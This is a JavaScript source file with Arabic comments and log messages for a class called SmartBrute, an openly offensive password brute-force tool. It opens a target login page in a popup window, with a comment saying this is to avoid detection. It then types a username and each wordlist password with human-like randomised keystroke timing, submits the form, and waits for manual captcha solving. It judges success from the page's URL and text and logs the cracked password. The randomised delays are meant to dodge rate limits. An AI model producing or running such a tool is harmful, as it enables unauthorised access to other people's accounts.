class SmartBrute {
    constructor(targetUrl, username, wordlist, delaySec, logFn) {
        this.targetUrl = targetUrl;
        this.username = username;
        this.wordlist = wordlist;
        this.delayMs = delaySec * 1000;
        this.log = logFn;
        this.isRunning = false;
        this.workerWindow = null;
    }

    stop() {
        this.isRunning = false;
        if (this.workerWindow) this.workerWindow.close();
        this.log('⏹️ تم إيقاف الهجوم.');
    }

    async start() {
        this.isRunning = true;
        this.log(`🚀 بدء الهجوم الذكي على: ${this.targetUrl}`);

        // 1. فتح نافذة منفصلة (ليس iframe) لتجنب الكشف
        this.workerWindow = window.open(this.targetUrl, '_blank', 'width=400,height=600');
        
        if (!this.workerWindow) {
            this.log('❌ فشل فتح النافذة. اسمح للنوافذ المنبثقة.');
            return;
        }

        // 2. انتظار تحميل الصفحة
        await new Promise(r => setTimeout(r, 3000));

        for (let i = 0; i < this.wordlist.length; i++) {
            if (!this.isRunning) break;
            const password = this.wordlist[i].trim();
            if (!password) continue;

            this.log(`🔑 [${i+1}/${this.wordlist.length}] تجربة: ${'*'.repeat(Math.min(password.length, 8))}`);

            try {
                // 3. محاكاة كتابة بشرية متقدمة
                await this.simulateTyping(this.username, password);

                // 4. ضغط زر الدخول
                await this.clickSubmit();

                // 5. انتظار + كشف Captcha
                await this.handleCaptcha();

                // 6. تحليل النتيجة
                const success = await this.checkSuccess();
                if (success) {
                    this.log(`✅✅✅ نجح! كلمة السر: ${password} ✅✅✅`);
                    return;
                }
            } catch (e) {
                this.log(`⚠️ خطأ: ${e.message}`);
            }

            // 7. تأخير ذكي (يتغير بشكل عشوائي)
            await new Promise(r => setTimeout(r, this.delayMs + Math.random() * 3000));
        }
        this.log('🏁 انتهى. لم يتم العثور على كلمة سر.');
    }

    async simulateTyping(user, pass) {
        const win = this.workerWindow;
        const doc = win.document;

        const userField = doc.querySelector('input[type="text"], input[type="email"], input[name="username"]');
        const passField = doc.querySelector('input[type="password"]');

        if (userField) {
            userField.value = '';
            userField.focus();
            for (const ch of user) {
                userField.value += ch;
                userField.dispatchEvent(new Event('input', { bubbles: true }));
                await new Promise(r => setTimeout(r, 100 + Math.random() * 150));
            }
        }

        if (passField) {
            passField.value = '';
            passField.focus();
            for (const ch of pass) {
                passField.value += ch;
                passField.dispatchEvent(new Event('input', { bubbles: true }));
                await new Promise(r => setTimeout(r, 100 + Math.random() * 150));
            }
        }
    }

    async clickSubmit() {
        const doc = this.workerWindow.document;
        const btns = doc.querySelectorAll('button, input[type="submit"]');
        for (const btn of btns) {
            if (/login|sign|دخول|submit/i.test(btn.innerText || btn.value || '')) {
                btn.click();
                return;
            }
        }
        // fallback
        const form = doc.querySelector('form');
        if (form) form.submit();
    }

    async handleCaptcha() {
        // منطق كشف الكابتشا
        const win = this.workerWindow;
        if (win.location.href.includes('captcha') || win.document.body.innerText.includes('captcha')) {
            this.log('🤖 تم اكتشاف كابتشا! في انتظار الحل اليدوي...');
            // عرض النافذة للمستخدم
            // (هنا يمكن إرسال حدث للواجهة الرئيسية)
        }
    }

    async checkSuccess() {
        const win = this.workerWindow;
        const body = win.document.body.innerText.toLowerCase();
        const url = win.location.href;
        
        if (url !== this.targetUrl && !body.includes('error') && !body.includes('wrong')) {
            return true;
        }
        return false;
    }
}